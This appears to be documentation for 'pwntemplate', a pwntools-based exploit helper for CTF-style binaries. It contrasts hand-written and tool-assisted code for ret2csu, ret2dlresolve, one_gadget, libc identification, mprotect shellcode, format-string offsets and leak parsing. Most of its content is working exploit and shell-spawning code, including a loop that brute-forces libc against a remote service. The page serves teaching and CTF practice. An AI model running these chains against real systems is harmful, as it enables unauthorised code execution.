# Traditional vs. pwntemplate

Every technique below is something you *can* do by hand with pwntools. The point
of `pwntemplate` is that the fiddly, error-prone bookkeeping — register layouts,
struct forging, constraint checking, padding — is recovered during analysis and
handed to you as a one-liner. You supply intent ("leak this, then return"); the
tool supplies the missing pieces.

---

## 1. Ret2CSU

The classic universal gadget. Manually you must locate both `__libc_csu_init`
gadgets, hardcode the register→argument mapping, set `rbx=0`/`rbp=1` so the
`call [r12+rbx*8]` loop runs exactly once, and pad the post-call pops precisely.

**By hand**
```python
csu_pop  = 0x40119a   # pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret
csu_call = 0x401180   # mov rdx,r15; mov rsi,r14; mov edi,r13d; call [r12+rbx*8]

def csu(fnptr, edi, rsi, rdx, ret_addr):
    return flat(
        csu_pop, 0, 1, fnptr, edi, rsi, rdx,   # rbx,rbp,r12,r13,r14,r15
        csu_call, b'A'*0x38, ret_addr,         # 0x38 = 7 post-call pops
    )

payload = b'A'*OFFSET + csu(elf.got['write'], 1, elf.got['write'], 8, elf.sym['main'])
```
Footguns: wrong padding, forgetting `rbx=0`, and — most common — assuming the
pop order when the compiler reordered the registers.

**With pwntemplate** — the layout is in `CSU_LAYOUT`; you say what you want:
```python
# leak: it picks write/puts/printf from the GOT and returns which one it used
payload, fn, got = Ret2Csu_leak(main_addr=elf.sym['main'])
io.sendline(b'A'*OFFSET + payload)
libc.address = u64(io.recv(6).ljust(8, b'\x00')) - libc.sym[fn]

# arbitrary call:
Ret2Csu(elf.plt['system'], rdi=binsh, rsi=0, rdx=0)
```

---

## 2. ret2dlresolve

Manually you forge `Elf64_Rela`, `Elf64_Sym`, and a fake symbol string, align
them, compute the relocation index, and drive the PLT stub — dozens of lines and
very version-sensitive.

**With pwntemplate** (verified viable first: dynamic + `.rel.plt` + lazy binding):
```python
payload = Ret2dlresolve_GETS(elf, source=elf.bss(0x100), offset=OFFSET)
io.sendline(payload)     # forged structures + stub call, built for you
```
`Ret2dlresolve_READ()` is provided for `read()`-based input instead of `gets()`.

---

## 3. one_gadget

`one_gadget` prints several candidates; the hard part is knowing **which** is
satisfiable at the call site.

**By hand**
```
$ one_gadget libc.so.6
0xe1e6f execve("/bin/sh", r9, r10)
    constraints: [r9] == NULL || r9 == NULL ...        # is that true here? unclear
```

**With pwntemplate** — the constraints are surfaced in the report and cached, and
a runtime helper lists them so you (or the AI) choose deliberately:
```python
for og in one_gadget():          # reads the workdir's one_gadget.txt
    log.info(og)                 # addr + its constraints
libc.address = leak - libc.sym['puts']
io.sendline(b'A'*OFFSET + p64(libc.address + 0xe1e6f))
```

---

## 4. libc identification from a leak

**By hand**: paste the leak into a libc-database web UI, eyeball the match,
copy offsets back.

**With pwntemplate** — programmatic, returns *all* candidates with resolved
symbols so you can brute the remote in a loop:
```python
for c in find_libc_rip(puts_leak, "puts"):
    io = start()
    io.sendline(b'A'*OFFSET + p64(RET) + p64(POP_RDI) + p64(c['binsh']) + p64(c['system']))
    if b'$' in io.clean(1):
        log.success(f"remote libc = {c['id']}"); io.interactive(); break
    io.close()
```
Each candidate: `{'id','base','system','binsh','symbols','sym'}`;
`c['sym']('read')` gives an absolute address. Narrow with a second leak via
`extra_symbols={"printf": printf_leak}`.

---

## 5. NX bypass (mprotect → shellcode)

Manually you decide static-vs-dynamic, set `rdi/rsi/rdx`, find `mprotect`/`read`
or a `syscall; ret` + `pop rax`, page-align the region, and thread a jump.

**With pwntemplate** — both paths auto-detected:
```python
chain, shell_addr = mprotect_rop()          # RWX elf.bss(), read shellcode, jump
io.sendline(cyclic(OFFSET) + chain)
io.sendline(asm(shellcraft.amd64.sh()))
```

---

## 6. Format string — finding the offset

**By hand**: send `%1$p.%2$p.%3$p…`, stare at output, count columns, guess which
index is your input.

**With pwntemplate** — the fuzzer probes automatically and classifies each slot
(INPUT OFFSET, CANARY, LIBC/PIE/STACK/HEAP address):
```bash
python3 -m pwntemplate.fuzzer ./chall -n 40
# [fmt] CONFIRMED — your input lands at %6$p   notable: {'STACK ADDRESS': 1}
```
The main tool runs this inline and prints the offset in the report.

---

## 7. Handling leaks

Once your payload leaks something, you still have to *pull the number out* of the
process output — and leaks arrive in two shapes: printed as ASCII hex
(`0x7f...`), or as raw little-endian bytes (a `puts`/`write` of a GOT slot). By
hand you write a different bit of parsing for each, per exploit.

**By hand**
```python
# ASCII-hex leak:
line = io.recvline()
leak = int(line.strip(), 16)

# ...or a raw 6-byte pointer, which needs padding + unpacking:
io.recvuntil(b'msg')
leak = u64(io.recv(6).ljust(8, b'\x00'))

# multiple leaks? more slicing, more recvs, more off-by-one bugs
```

**With pwntemplate** — `get_leak()` takes the process (or raw bytes) and returns
**every** leak it finds as a list, handling both ASCII-hex *and* raw
pointer-shaped words (amd64 words ending in `\x7f`/`\x55`/`\x56` → libc/PIE/stack)
in one call:

```python
leaks = get_leak(io)                 # e.g. [0x7f...d20, 0x55...040]
libc.address = leaks[0] - libc.sym.write
```

You filter by picking an index instead of writing bespoke `recv`/`unpack`/`ljust`
glue every time. It's the same helper used in the [ret2csu example](../examples/ret2csu/)
(`leak = get_leak(io); libc_base = leak[0] - libc.symbols.write`).

---

**Bottom line:** the manual columns above are *correct* — they're just the parts
that break exploits when a number is off by 8. `pwntemplate` derives those
numbers from the binary during analysis so your exploit script stays about
intent, not arithmetic.
